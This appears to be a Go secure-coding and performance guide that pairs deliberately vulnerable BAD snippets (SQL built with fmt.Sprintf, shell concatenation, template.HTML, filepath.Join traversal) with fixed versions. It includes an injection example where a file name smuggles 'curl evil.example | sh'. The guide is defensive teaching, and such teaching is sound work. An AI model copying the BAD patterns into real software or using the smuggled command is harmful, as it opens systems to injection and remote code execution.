# Go — secure and fast

Read this whenever the code is Go: an HTTP or gRPC service, a worker, a CLI, a library.
It maps S1–S20 and P1–P16 to Go's exact APIs and shows the traps that cause real incidents in Go services.

Contents: [Orient](#orient) · [Security rules in Go](#security-rules-in-go) · [Performance rules in Go](#performance-rules-in-go) · [Concurrency model](#concurrency-model) · [Errors and resources](#errors-and-resources) · [Frameworks and architecture fit](#frameworks-and-architecture-fit) · [Verify](#verify) · [Checklist](#checklist)

**Baseline** (checked 2026-12)

| Item | Current |
|---|---|
| Releases | Go 1.27 (1.27.5) and Go 1.26 (1.26.12) are supported; 1.25 and older are end-of-life (a release is supported until two newer ones exist) |
| What each release added | 1.22: per-iteration loop variables, `ServeMux` patterns `"GET /orders/{id}"` + `r.PathValue` · 1.23: range-over-func iterators · 1.24: `os.Root`, `b.Loop`, `crypto/rand.Text`, `tool` lines in go.mod, FIPS 140-3 mode (`GOFIPS140`, `GODEBUG=fips140`) · 1.25: container-aware `GOMAXPROCS`, `http.CrossOriginProtection`, `testing/synctest`, `WaitGroup.Go` · 1.26: Green Tea GC on by default, `errors.AsType` · 1.27: `encoding/json/v2` stable (and `encoding/json` runs on its engine), standard `uuid` package, `goroutineleak` profile, generic methods |
| Package manager | Go modules: `go.mod` + `go.sum`; tools pinned with `go get -tool <pkg>`, run with `go tool <name>` (1.24+) |
| Formatter | `gofmt` (`go fmt ./...`); `golangci-lint fmt` for `goimports` / `gofumpt` |
| Linter / static analysis | `go vet`; staticcheck 2026.2; golangci-lint v2.16 (config starts with `version: "2"`; default set: `errcheck`, `govet`, `ineffassign`, `staticcheck`, `unused`); gosec v2.31 |
| Type checker | the compiler: `go build ./...` |
| Test runner | `go test` with `-race`, native fuzzing (`-fuzz`), `testing/synctest` |
| Dependency audit | `govulncheck` v1.11 (reports vulnerable code your program can reach) |
| Profiler | `net/http/pprof`, `runtime/pprof`, `go tool pprof`, `go tool trace` |
| Benchmark tool | `testing.B` + `benchstat` (`golang.org/x/perf/cmd/benchstat`) |

The project's manifest decides; this table only tells you what is current.

## Orient

- `go.mod`: the `go 1.N` line is the language version **and** switches behaviour (loop variables need `go 1.22`, cgroup-aware `GOMAXPROCS` needs `go 1.25`). Use an API only if the `go` line is at least the release that added it. `toolchain go1.N.P` pins the compiler; `require` lists the frameworks (gin, chi, echo, fiber, pgx, gorm, ent); a major version is part of the import path (`github.com/jackc/pgx/v5`).
- Other markers: `go.sum` (hashes; committed), `go.work` (workspace), `vendor/`, `.golangci.yml`, `sqlc.yaml`, `buf.yaml`, `atlas.hcl`, `Makefile` / `Taskfile.yml`.
- Commands: `go version` · `go list -m all` · `go env GOFLAGS GOPRIVATE GOTOOLCHAIN` · build `go build ./...` · test `go test -race ./...` · lint `go vet ./... && golangci-lint run` · audit `govulncheck ./...`.
- Before adding a dependency run `go list -m -versions <module-path>`: an error means the path does not exist (S17).

## Security rules in Go

| ID | Use | Never |
|---|---|---|
| S1 | `db.QueryContext(ctx, "... WHERE id = $1", id)` (`$1` PostgreSQL, `?` MySQL / SQLite); pgx `pool.Query(ctx, sql, args...)`; lists as `= ANY($1)`; table / column / sort names from a `map[string]string` allowlist; `sqlc` for generated typed queries; `exec.CommandContext(ctx, bin, arg1, arg2)` | `fmt.Sprintf` or `+` into SQL; GORM `Where(fmt.Sprintf(...))`, `Order(input)`, `Select(input)`, `Pluck(input, &v)`, `Table(input)`, `First(&u, inputString)` (all raw SQL); `exec.Command("sh", "-c", s)` |
| S2 | `http.MaxBytesReader`, `dec.DisallowUnknownFields()`, trailing-data check; then `validator.New(validator.WithRequiredStructEnabled()).Struct(in)` with tags such as `validate:"required,min=1,max=100"`; `strconv.ParseInt(s, 10, 32)` at the target width, then a range check (for example 1 to 10,000) before any arithmetic | `io.ReadAll(r.Body)` + `json.Unmarshal`; `strconv.Atoi` followed by `int32(n)` (4294967297 becomes 1: conversions and overflow wrap silently, gosec G115); decoding the request straight into the database model |
| S3 | `html/template` (escapes per HTML / attribute / JS / URL context); JSON via `json.NewEncoder(w).Encode(v)` with `Content-Type: application/json`; log values as `slog` attributes | `text/template` for HTML; `template.HTML(x)`, `template.JS(x)`, `template.URL(x)`, `template.HTMLAttr(x)` on request data; `fmt.Fprintf(w, "<p>%s</p>", x)`; `template.New("t").Parse(userInput)` |
| S4 | `encoding/json` into typed structs behind a size cap; YAML: `yaml.Load(data, &cfg, yaml.WithKnownFields())` from `go.yaml.in/yaml/v4`, or `dec.KnownFields(true)` in `go.yaml.in/yaml/v3` (security fixes only) | `gopkg.in/yaml.v3` in new code (archived 2025-04); `encoding/gob` on untrusted bytes; decoding into `map[string]any` and trusting the shape; any decoder on an uncapped reader |
| S5 | `os.OpenRoot(dir)` then `root.Open` / `root.Create` / `root.OpenFile(name, ...)`, or `os.OpenInRoot(dir, name)` (1.24+); `http.FileServerFS(root.FS())` for public trees only (it lists directories and serves dotfiles); stored name = `rand.Text()`; type from `http.DetectContentType(first512)`; archives: per entry require `filepath.IsLocal(name)` and `f.Mode().IsRegular()`, cap entry count and total bytes (`io.CopyN(dst, rc, max+1)`), write through `os.Root` | `filepath.Join(base, name)` or `filepath.Clean` as containment; `strings.HasPrefix(path, base)`; `http.Dir` on a directory users can write (follows symlinks out); `http.ServeFile(w, r, userPath)`; `FileHeader.Filename` as a path; `io.Copy` from a zip / gzip reader without a cap |
| S6 | `net.Dialer{Control: fn}` that rejects non-public IPs after resolution, `Transport.Proxy = nil`, `CheckRedirect`, `Client.Timeout`, `io.LimitReader` (code below) | `http.Get(userURL)`; validating the host name or a `net.LookupIP` result and then dialing by name (DNS rebinding) |
| S7 | golang-jwt v5: `jwt.ParseWithClaims(raw, &claims, keyFunc, jwt.WithValidMethods([]string{"RS256"}), jwt.WithExpirationRequired(), jwt.WithIssuer(iss), jwt.WithAudience(aud))`, any error → 401; OIDC: `github.com/coreos/go-oidc/v3`; auth middleware wraps the whole mux and public routes are the listed exception; `http.Cookie{HttpOnly: true, Secure: true, SameSite: http.SameSiteLaxMode}` | `jwt.Parse(raw, keyFunc)` with no options (no algorithm pin; a token without `exp` is accepted); `ParseUnverified`; `jwt.WithoutClaimsValidation()` |
| S8 | owner / tenant in every statement: `WHERE id = $1 AND tenant_id = $2`; identity read from `r.Context()` (set by the auth middleware under an unexported key type); `sql.ErrNoRows` / `pgx.ErrNoRows` → 404; input DTO structs separate from models | fetch by id alone, then return it; tenant, role or user id taken from the body, query or a client header; `c.ShouldBindJSON(&dbModel)` |
| S9 | new systems: `argon2.IDKey(pw, salt, 3, 64*1024, 4, 32)` with a 16-byte `crypto/rand` salt, stored together with the salt and parameters, behind a semaphore (64 MiB per call); existing bcrypt: `bcrypt.GenerateFromPassword(pw, 12)` + `bcrypt.CompareHashAndPassword` (both `golang.org/x/crypto`); reset tokens `rand.Text()`, stored as `sha256.Sum256([]byte(token))` | `sha256` / `md5` of a password; ignoring `bcrypt.ErrPasswordTooLong` (input over 72 bytes); tokens from `math/rand` or `time.Now()` |
| S10 | `crypto/rand` for every secret; `subtle.ConstantTimeCompare` / `hmac.Equal`; AEAD: `cipher.NewGCMWithRandomNonce(block)` (1.24+) or `chacha20poly1305.NewX`; the zero `tls.Config` (TLS 1.2+, verification on), private CA through `RootCAs` | `InsecureSkipVerify: true`; `math/rand` and `math/rand/v2` (fast, not for secrets); `==` / `bytes.Equal` on tokens or MACs; `crypto/md5`, `crypto/sha1`, `crypto/des`; CBC without a MAC; a reused GCM nonce |
| S11 | `os.Getenv` or a secret manager read once at startup into a config struct; secret types implementing `slog.LogValuer` that return `slog.StringValue("[redacted]")` | secrets in source, `go:embed`, `-ldflags -X`, URLs or logs; `log.Printf("%+v", cfg)`; a DSN inside an error message |
| S12 | response structs with explicit `json` tags; `json:"-"` on hashes and tokens | returning GORM / ent / sqlc models from handlers |
| S13 | `http.Server` with all four timeouts + `MaxHeaderBytes`; `http.MaxBytesReader`; `http.TimeoutHandler(h, 10*time.Second, "timeout")` (buffers the response: not for streams); `errgroup.SetLimit`; `rate.NewLimiter` (`golang.org/x/time/rate`) per client key in a bounded cache; `regexp` is RE2 (linear time) | `http.ListenAndServe(addr, h)` (no timeouts at all); uncapped `io.ReadAll`; `r.ParseMultipartForm(n)` as the size cap (`n` limits memory, the rest goes to temp files: wrap the body in `MaxBytesReader` first); `make([]T, n)` with `n` from the request; one goroutine per request item |
| S14 | `tx, err := db.BeginTx(ctx, nil)` + `defer tx.Rollback()`; conditional write `UPDATE stock SET qty = qty - $1 WHERE id = $2 AND qty >= $1`, then check `res.RowsAffected()`; `SELECT ... FOR UPDATE` inside the tx; a unique index for idempotency keys; money as `int64` minor units | read, check in Go, write in separate statements; `float64` for money; a `sync.Mutex` as the only guard when more than one instance runs |
| S15 | `http.NewCrossOriginProtection()` (1.25+) around the mux, `AddTrustedOrigin("https://app.example.com")`; CORS `cors.New(cors.Options{AllowedOrigins: []string{"https://app.example.com"}, AllowCredentials: true})` (`github.com/rs/cors`); security headers in one middleware; redirect targets from a fixed map | state changes on `GET` (the protection always lets `GET` / `HEAD` / `OPTIONS` through); `cors.Default()`, an empty `AllowedOrigins` or `"*"` (all three allow every origin), an `AllowOriginFunc` returning `true`; `http.Redirect(w, r, r.FormValue("next"), 302)`; `gorilla/csrf` (advisory GO-2025-3884 had no fixed release when checked) |
| S16 | wrap upward with `fmt.Errorf("load order: %w", err)`; one boundary function maps errors to status + generic body + request id and logs with `slog.ErrorContext`; panic recovery middleware | `http.Error(w, err.Error(), 500)`; `_ = f()` or a dropped error return (`errcheck` finds them); `panic` for expected failures; `log.Fatal` outside `main` |
| S17 | committed `go.sum`; `go mod verify`; `govulncheck ./...`; CI check `go mod tidy -diff` (1.23+) and the default `-mod=readonly`; `GOPRIVATE=git.example.com/*` for private modules; a `toolchain` line | `GOFLAGS=-mod=mod` in CI; `GOSUMDB=off`, `GOINSECURE`, `GOPRIVATE=*`; a `replace` to a fork left in go.mod; `go install tool@latest` in CI |
| S18 | pure Go first; `unsafe.Slice` / `unsafe.String` in one small file with the invariant written down; cgo: `C.CString` with `defer C.free(unsafe.Pointer(p))`, lengths checked before `C.GoBytes`; `go test -race` (also turns on pointer checks); fuzz every parser with `go test -fuzz` | `reflect.SliceHeader` / `reflect.StringHeader`; a `uintptr` kept in a variable; writing to bytes obtained from a string; data races (a race on a slice, map or interface breaks memory safety) |
| S19 | pprof and metrics on a separate `127.0.0.1` listener with its own mux; `gin.SetMode(gin.ReleaseMode)`; container runs as non-root; database role without DDL rights | `import _ "net/http/pprof"` in a binary that serves `http.DefaultServeMux` publicly (it registers `/debug/pprof/`); `http.ListenAndServe(":6060", nil)` |
| S20 | decode model output with the same strict decoder and validator as any request; `context.WithTimeout` on every model call | passing model output to `exec`, SQL text, `template.HTML` or a file path |

### S1 — SQL built with fmt.Sprintf

Placeholders carry values, never identifiers: a sort column comes from a fixed map. GORM, ent, bun and sqlx bind values too, but every method that accepts a string fragment is raw SQL.

```go
// BAD: the value and the sort column are both formatted into the SQL text
func listBad(ctx context.Context, db *sql.DB, status, sort string) (*sql.Rows, error) {
	return db.QueryContext(ctx, fmt.Sprintf(
		"SELECT id, total_cents FROM orders WHERE status = '%s' ORDER BY %s", status, sort))
}

// GOOD: values are bound, the tenant scopes the query (S8), the column comes from an allowlist
var orderSorts = map[string]string{"created": "created_at", "total": "total_cents"}

func listGood(ctx context.Context, db *sql.DB, tenantID int64, status, sortKey string, limit int) (*sql.Rows, error) {
	col, ok := orderSorts[sortKey]
	if !ok {
		return nil, ErrBadSort // the handler answers 400
	}
	return db.QueryContext(ctx, "SELECT id, total_cents FROM orders WHERE tenant_id = $1 AND status = $2 ORDER BY "+
		col+" DESC LIMIT $3", tenantID, status, limit)
}
```

### S1 — commands through a shell

`exec.Command` runs no shell, so separate arguments cannot be re-parsed. Since Go 1.19 a binary found in the current directory is refused (`exec.ErrDot`): keep it that way and never set `cmd.Err = nil`.

```go
// BAD: a shell parses the string; the name "a.log; curl evil.example | sh" runs a second command
func compressBad(name string) error {
	return exec.Command("sh", "-c", "gzip --keep "+name).Run()
}

// GOOD: fixed binary, one element per argument, "--" stops option parsing, the context bounds run time
func compressGood(ctx context.Context, path string) error {
	ctx, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "/usr/bin/gzip", "--keep", "--", path)
	cmd.Env = []string{"PATH=/usr/bin:/bin"} // do not hand os.Environ() secrets to the child
	cmd.WaitDelay = 5 * time.Second          // stop waiting on inherited pipes after cancellation
	return cmd.Run()
}
```

### S2 / S13 — a server with no timeouts and an unbounded body

`http.ListenAndServe` and a bare `http.Server{}` have no timeouts: slow clients hold connections for ever. `json.Decoder` accepts unknown fields and ignores bytes after the first value unless told otherwise.

```go
// GOOD: every phase of a connection is bounded; CrossOriginProtection (1.25+) rejects cross-site unsafe requests (S15)
func newServer(h http.Handler) *http.Server {
	return &http.Server{
		Addr:              ":8080",
		Handler:           http.NewCrossOriginProtection().Handler(h),
		ReadHeaderTimeout: 5 * time.Second,
		ReadTimeout:       15 * time.Second,
		WriteTimeout:      30 * time.Second, // for streaming set per-request deadlines with http.NewResponseController
		IdleTimeout:       60 * time.Second,
		MaxHeaderBytes:    64 << 10,
	}
}

// GOOD: 1 MiB cap, unknown fields rejected, exactly one JSON value; then validate the fields (S2)
func decodeJSON(w http.ResponseWriter, r *http.Request, dst any) error {
	dec := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20))
	dec.DisallowUnknownFields()
	if err := dec.Decode(dst); err != nil {
		return err // errors.As(err, new(*http.MaxBytesError)) -> 413, otherwise 400
	}
	if _, err := dec.Token(); err != io.EOF {
		return errors.New("body must hold a single JSON value")
	}
	return nil
}
```

With `go 1.27` or later, `json.UnmarshalRead(body, dst, json.RejectUnknownMembers(true))` from `encoding/json/v2` does the same in one call and also rejects duplicate keys, invalid UTF-8 and wrong-case field names. Keep the `http.MaxBytesReader`.

### S3 — template.HTML switches escaping off

Parse `html/template` files once at startup; pass plain strings. Rich text from users goes through a sanitizer (`github.com/microcosm-cc/bluemonday`) before it may be wrapped in `template.HTML`.

```go
// BAD: template.HTML means "already safe", so the comment body is written raw (stored XSS)
func renderBad(w io.Writer, c Comment) error {
	return page.Execute(w, map[string]any{"Body": template.HTML(c.Body)})
}

// GOOD: html/template escapes the string for the context it lands in
func renderGood(w io.Writer, c Comment) error {
	return page.Execute(w, map[string]any{"Body": c.Body})
}
```

### S5 — filepath.Clean is not containment

`Clean` and `Join` only tidy the text. `filepath.IsLocal` rejects `..` and absolute paths but knows nothing about symlinks. `os.Root` (1.24+) checks every path component, including symlink targets; absolute symlinks are refused even when they point inside. It does not stop bind mounts or `/proc` files; outside the standard library, `github.com/cyphar/filepath-securejoin` documents its `SecureJoin` as unsafe against a racing attacker and points to its `pathrs-lite` subpackage.

```go
// BAD: "../../etc/passwd" or a symlink inside base leaves the directory
func openBad(base, name string) (*os.File, error) {
	return os.Open(filepath.Join(base, filepath.Clean(name)))
}

// GOOD: uploads, err := os.OpenRoot("/srv/uploads") once at startup; every access goes through it
func openGood(uploads *os.Root, name string) (*os.File, error) {
	return uploads.Open(name) // error for "..", absolute paths and symlinks that point outside
}
```

### S6 — fetching a user-supplied URL

Check scheme and host allowlist first (`u.Scheme == "https"`), then let the dialer verify the address that is actually connected to; it runs again for every redirect hop. When there is a host allowlist, check `req.URL.Hostname()` against it in `CheckRedirect` too.

```go
var publicV6 = netip.MustParsePrefix("2000::/3") // everything else (::/96, 64:ff9b::/96 NAT64, fec0::/10) can hide an internal IPv4

var notPublic = []netip.Prefix{ // ranges the netip predicates below do not cover
	netip.MustParsePrefix("0.0.0.0/8"), netip.MustParsePrefix("100.64.0.0/10"), netip.MustParsePrefix("192.0.0.0/24"),
	netip.MustParsePrefix("198.18.0.0/15"), netip.MustParsePrefix("240.0.0.0/4"), netip.MustParsePrefix("168.63.129.16/32"), // Azure platform
	netip.MustParsePrefix("2002::/16"), netip.MustParsePrefix("2001::/23"), // 6to4, Teredo
}

// GOOD: address is the resolved IP:port being dialed, so DNS rebinding and redirects cannot bypass it; only port 443 passes
func publicOnly(network, address string, _ syscall.RawConn) error {
	ap, err := netip.ParseAddrPort(address)
	if err != nil {
		return err
	}
	ip := ap.Addr().Unmap()                            // ::ffff:127.0.0.1 -> 127.0.0.1
	blocked := !ip.IsGlobalUnicast() || ip.IsPrivate() // loopback, link-local (169.254.169.254), multicast, RFC 1918, fc00::/7
	blocked = blocked || ap.Port() != 443 || (ip.Is6() && !publicV6.Contains(ip))
	for _, p := range notPublic {
		blocked = blocked || p.Contains(ip)
	}
	if blocked {
		return fmt.Errorf("blocked address %s", ap)
	}
	return nil
}

var fetchClient = &http.Client{
	Timeout: 10 * time.Second,
	Transport: &http.Transport{
		Proxy:       nil, // through a proxy the dialer would only see the proxy's address
		DialContext: (&net.Dialer{Timeout: 3 * time.Second, Control: publicOnly}).DialContext,
	},
	CheckRedirect: func(req *http.Request, via []*http.Request) error {
		if len(via) >= 3 || req.URL.Scheme != "https" {
			return errors.New("redirect refused")
		}
		return nil
	},
}
```

Read the response through `io.LimitReader(resp.Body, max+1)` and fail when more than `max` bytes arrive.

### S9 / S10 — secrets, password hashes, comparisons

```go
// BAD: math/rand/v2 is not a CSPRNG; one SHA-256 is brute-forced at GPU speed; == leaks timing
func tokenBad() string               { return strconv.FormatUint(mrand.Uint64(), 36) }
func hashBad(pw string) [32]byte     { return sha256.Sum256([]byte(pw)) }
func keyOKBad(got, want string) bool { return got == want }

// GOOD: crypto/rand.Text (1.24+) has at least 128 bits; before 1.24: rand.Read(b), check its error, base64.RawURLEncoding
func newToken() string { return rand.Text() }

// GOOD: for a project already on bcrypt; new systems use argon2id with the parameters in the S9 row
func hashPassword(pw string) ([]byte, error) {
	return bcrypt.GenerateFromPassword([]byte(pw), 12) // ErrPasswordTooLong above 72 bytes: answer 400
}

// GOOD: hashing first makes both inputs 32 bytes, so neither content nor length leaks
func keyOK(got, want string) bool {
	g, w := sha256.Sum256([]byte(got)), sha256.Sum256([]byte(want))
	return subtle.ConstantTimeCompare(g[:], w[:]) == 1
}
```

## Performance rules in Go

| ID | Do | Avoid |
|---|---|---|
| P1 | `go test -bench` with `-count=10` compared by `benchstat`; `go tool pprof`; state the metric before changing code | conclusions from one run; benchmarks run with `-race`; "faster" without numbers |
| P2 | `map[K]V` / `map[K]struct{}` for lookups; `slices.Sort` once + `slices.BinarySearch`; `container/heap` for top-k | `slices.Contains` or `slices.Index` inside a loop over growing data; sorting inside a loop |
| P3 | `make([]T, 0, n)`, `make(map[K]V, n)`; `[]T` of small structs; `slices.Clone` when the result must not alias; `s[lo:hi:hi]` so `append` cannot overwrite the parent | `[]*T` of small structs (GC scans every pointer); a 10-byte sub-slice that pins a 100 MB buffer (copy with `bytes.Clone` / `strings.Clone`); `any` boxing in hot loops |
| P4 | `strings.Builder` + `Grow`; `strconv.AppendInt`, `fmt.Appendf(buf, ...)`; reused `[]byte` / `bytes.Buffer`; `sync.Pool` of pointers, `Reset` before use; inspect with `go build -gcflags=-m=2` and `b.ReportAllocs()` | `s += x` in a loop; `fmt.Sprintf` for plain conversions on hot paths; `[]byte(s)` / `string(b)` round trips; returning pointers from hot functions "to avoid a copy" (forces a heap allocation); pooling buffers of unbounded size |
| P5 | `io.Copy(dst, src)`; `bufio.NewReader` / `bufio.NewWriter` (check the `Flush` error); `json.NewDecoder(r)` with `dec.Token()` then `for dec.More()` for arrays; `rows.Next()` loops; `http.ServeContent` | `io.ReadAll` / `os.ReadFile` on input you do not bound; `bufio.Scanner` without `scanner.Buffer(buf, max)` and `scanner.Err()` (lines over 64 KiB stop the scan) |
| P6 | `WHERE id = ANY($1)`; pgx `pool.SendBatch(ctx, batch)` and `pool.CopyFrom(ctx, pgx.Identifier{"items"}, cols, pgx.CopyFromRows(rows))`; GORM `Preload("Items")`, `Joins("Customer")`, `CreateInBatches(rows, 500)`, `Select("id", "name")`; ent `.WithItems()`, `CreateBulk` | a query inside `for` over rows; touching a GORM association per row; `db.Find(&all)` without `Limit`; row-by-row `INSERT` |
| P7 | `db.SetMaxOpenConns(n)`, `db.SetMaxIdleConns(n)` (same `n`), `db.SetConnMaxLifetime(30*time.Minute)`, `db.SetConnMaxIdleTime(5*time.Minute)`; pgxpool: `pool_max_conns=20` in the DSN (default `max(4, NumCPU)`); `defer rows.Close()` + `rows.Err()`; `db.PrepareContext` for a statement reused in a loop (pgx caches prepared statements itself) | the defaults (open connections unlimited, only 2 kept idle); a missing `rows.Close()` (the connection never returns to the pool); HTTP calls inside a transaction; `OFFSET` for deep pages |
| P8 | one package-level `*http.Client`; `http.DefaultTransport.(*http.Transport).Clone()` with `MaxIdleConnsPerHost` raised (default 2) to the upstream concurrency; `defer resp.Body.Close()` and read the body to EOF so the connection is reused | `&http.Client{}` or `&http.Transport{}` per request; an unclosed `resp.Body` (leaks the connection and its goroutines); counting on `Close` alone for reuse (only 1.27+ drains a small unread rest) |
| P9 | a goroutine per blocking task is fine when bounded: `errgroup.Group.SetLimit(n)`, `semaphore.NewWeighted(n)`, a fixed worker pool on a buffered channel; CPU-bound work: `n = runtime.GOMAXPROCS(0)` | `go f()` per item of request-sized input; an unbuffered result channel plus an early return (senders block for ever); `time.Sleep` polling |
| P10 | `sync.Mutex` and short critical sections; `sync.RWMutex` only for read-mostly state with longer sections; `atomic.Int64`, `atomic.Pointer[T]` for counters and config snapshots; shard a map by key hash only after a mutex profile shows contention; `sync.Map` only for write-once / read-many keys or goroutines working on disjoint keys | a lock held across I/O or a channel send; nested `RLock` (deadlocks once a writer waits); copying a struct that holds a mutex (`go vet` copylocks) |
| P11 | `ctx context.Context` as first parameter; `context.WithTimeout(ctx, d)` + `defer cancel()`; `http.NewRequestWithContext`; `db.QueryContext` / `ExecContext`; `exec.CommandContext`; retries with backoff and jitter only for idempotent calls | `http.Get`, `http.Post`, `http.DefaultClient` (no timeout); `db.Query` / `db.Exec` without a context; `context.Background()` inside a request path; a context stored in a struct |
| P12 | `singleflight.Group.Do(key, fn)` (`golang.org/x/sync/singleflight`) against stampedes, where `fn` uses `context.WithoutCancel(ctx)` + its own timeout (otherwise the first caller's cancellation fails every waiter); a size- and TTL-bounded cache such as `expirable.NewLRU` (`github.com/hashicorp/golang-lru/v2/expirable`); tenant / user id inside the key | a package-level `map` that only grows; per-user data cached under a key without the user id |
| P13 | durable background work in `river` (PostgreSQL; enqueue in the same transaction with `InsertTx`) or `asynq` (Redis); `regexp.MustCompile` and template parsing at package level; `sync.OnceValue` for lazy setup | `regexp.MustCompile` or `template.ParseFiles` inside a handler; `go func()` for work that must survive a restart |
| P14 | see "Runtime settings" below: `GOMAXPROCS`, `GOMEMLIMIT`, `GOGC`, `default.pgo` | `GOGC=off` without `GOMEMLIMIT`; `GOMEMLIMIT` equal to the full container limit; manual `runtime.GC()`; a `-race` binary in production (2–20× slower) |
| P16 | `slog` attributes with durations; OpenTelemetry (`otelhttp.NewHandler`); `runtime/metrics`; a kept `Benchmark*` for the hot path | dropping validation, authorization or `-race` tests for speed; `unsafe` conversions without a benchmark that proves the gain |

### P1 — benchmark, compare, profile

Goroutines are scheduled preemptively on `GOMAXPROCS` OS threads; blocking I/O parks only the goroutine. So the cost to look for is allocation, contention and unbounded fan-out, not "blocking".

In a benchmark, do the setup first, call `b.ReportAllocs()`, then loop with `for b.Loop() { encode(io.Discard, in) }` (1.24+): it leaves the setup out of the timing and keeps the compiler from deleting the call. Before 1.24: `b.ResetTimer()` + `for i := 0; i < b.N; i++`.

```bash
go test -run='^$' -bench=Encode -benchmem -count=10 ./internal/codec | tee new.txt
benchstat old.txt new.txt        # a "~" in the delta column means no significant difference
go test -run='^$' -bench=Encode -cpuprofile=cpu.pprof -memprofile=mem.pprof ./internal/codec
go tool pprof -http=localhost:8081 cpu.pprof          # flame graph; mem.pprof: sample index alloc_space
curl -s -o cpu.pprof 'http://127.0.0.1:6060/debug/pprof/profile?seconds=30'   # live service, admin listener
curl -s 'http://127.0.0.1:6060/debug/pprof/goroutine?debug=2' | head -50      # what every goroutine waits on
go test -trace=trace.out ./internal/codec && go tool trace trace.out          # scheduler and GC latency
```

Mutex and block profiles are empty until the program calls `runtime.SetMutexProfileFraction(5)` and `runtime.SetBlockProfileRate(n)`. `/debug/pprof/goroutineleak` (1.27+) lists goroutines that can never wake up.

### P4 — buffer reuse with sync.Pool

Use it only when `alloc_space` shows the buffer on top. Store pointers (`*bytes.Buffer`), call `Reset()` right after `Get()`, keep no reference after `Put()`, and do not `Put` a buffer whose `Cap()` exceeds a fixed size (for example 64 KiB). A pooled buffer that is not reset leaks one request's data into the next (S12).

### P9 — unbounded goroutines

```go
// BAD: "for ... { go fetch(context.Background(), u) }" has no limit, no cancellation, and loses every error
// GOOD: at most 8 in flight; the first error cancels ctx for the rest and Wait returns it
func fetchAllGood(ctx context.Context, urls []string) ([]Result, error) {
	g, ctx := errgroup.WithContext(ctx)
	g.SetLimit(8)
	out := make([]Result, len(urls))
	for i, u := range urls {
		g.Go(func() error { // i and u are per-iteration with "go 1.22"+; older: add i, u := i, u
			r, err := fetch(ctx, u)
			out[i] = r // each goroutine writes its own index: no lock needed
			return err
		})
	}
	if err := g.Wait(); err != nil {
		return nil, err
	}
	return out, nil
}
```

### P6 / P7 — N+1 and leaked rows

```go
// BAD: a QueryContext per order inside "for range orders", without rows.Close(): N+1, and each call keeps a pooled connection
// GOOD: one round trip (the caller caps len(orderIDs)); Close on every path; rows.Err reports a mid-stream failure
func itemsGood(ctx context.Context, db *sql.DB, tenantID int64, orderIDs []int64) (map[int64][]Item, error) {
	rows, err := db.QueryContext(ctx,
		"SELECT order_id, sku, qty FROM order_items WHERE tenant_id = $1 AND order_id = ANY($2)", tenantID, orderIDs)
	if err != nil {
		return nil, fmt.Errorf("query items: %w", err)
	}
	defer rows.Close()
	out := make(map[int64][]Item, len(orderIDs))
	for rows.Next() {
		var it Item
		if err := rows.Scan(&it.OrderID, &it.SKU, &it.Qty); err != nil {
			return nil, fmt.Errorf("scan item: %w", err)
		}
		out[it.OrderID] = append(out[it.OrderID], it)
	}
	return out, rows.Err()
}
```

A `[]int64` binds directly with the pgx driver (`github.com/jackc/pgx/v5/stdlib`); with `lib/pq` wrap it in `pq.Array`; for MySQL generate one `?` per element. With native pgx, `pgx.CollectRows(rows, pgx.RowToStructByName[Item])` closes the rows and returns their error. In GORM the same fix is `db.WithContext(ctx).Preload("Items").Where("tenant_id = ?", tenantID).Limit(50).Find(&orders)`: two queries instead of N+1.

### P8 / P11 — the default HTTP client

`http.DefaultClient` never times out. Build one client at startup: `t := http.DefaultTransport.(*http.Transport).Clone()` (keeps dial and TLS timeouts, proxy support, HTTP/2), `t.MaxIdleConnsPerHost = 32`, then `&http.Client{Timeout: 10 * time.Second, Transport: t}`.

```go
// GOOD: context deadline, status check, bounded read, body closed on every path
func getRate(ctx context.Context, c *http.Client, url string) (Rate, error) {
	var out Rate
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return out, err
	}
	resp, err := c.Do(req)
	if err != nil {
		return out, fmt.Errorf("get rate: %w", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return out, fmt.Errorf("get rate: status %d", resp.StatusCode)
	}
	err = json.NewDecoder(io.LimitReader(resp.Body, 1<<20)).Decode(&out)
	return out, err
}
```

### P13 — JSON cost

`encoding/json` uses reflection. From Go 1.27 it runs on the v2 engine (the release notes report much faster unmarshalling, marshalling about equal). `json.NewEncoder(w).Encode(v)` does not stream: it builds the whole document in memory, then writes it once. For large lists encode one element at a time inside the `rows.Next()` loop, or use `json.MarshalWrite(w, v)` from `encoding/json/v2` (1.27+), which flushes in small chunks; after the first chunk the status code can no longer change. Switch to a generated or JIT encoder (`easyjson`, `github.com/bytedance/sonic`, `github.com/goccy/go-json`) or to protobuf only when a profile shows JSON on top. Do not add `json-iterator/go`: archived 2025-12.

### P14 — runtime settings

- `GOMAXPROCS`: with `go 1.25`+ in go.mod and no env override, Linux builds follow the cgroup CPU limit and re-read it periodically. Older `go` line or toolchain: set `GOMAXPROCS` to the CPU limit yourself (or import `go.uber.org/automaxprocs`); otherwise a 2-CPU container on a 64-core node runs 64 threads and gets throttled.
- `GOMEMLIMIT` is not derived from the container limit: set it to about 90% of it (`GOMEMLIMIT=1800MiB` for 2 GiB). `GOGC` (default 100) trades memory for GC CPU; change it only with a heap profile and GC metrics.
- PGO: commit a production CPU profile as `default.pgo` in the `main` package directory; `go build` applies it automatically (`-pgo=auto`). Refresh it after large changes.

## Concurrency model

- Safe to share: `*sql.DB`, `*pgxpool.Pool`, `*http.Client`, `*http.Transport`, `*slog.Logger`, compiled `*regexp.Regexp`, parsed templates, immutable data. Not safe: maps, slices, `bytes.Buffer`, `strings.Builder`, `*pgx.Conn`, `pgx.Tx` / `*sql.Tx`, a framework request context (`*gin.Context`, fiber `Ctx`) after the handler has returned.
- Every HTTP handler runs in its own goroutine, so any package-level variable or struct field a handler writes needs a mutex or an atomic, with the mutex declared next to the field it guards. Concurrent map writes are a fatal error that `recover()` cannot catch: one racy handler kills the process.
- Data races also break memory safety (S18). `go test -race` in CI is mandatory; it only reports races on paths the tests execute.
- Every goroutine needs a way out: send with `select { case ch <- v: case <-ctx.Done(): return }`, size result channels to the number of senders, or use `errgroup`. A leaked goroutine keeps its stack, its buffers and often a connection: leaks driven by requests are a denial of service (S13).
- A panic in a goroutine you started kills the whole process (net/http recovers only its own handler goroutine): put `defer` + `recover()` + log at the top of long-lived workers.
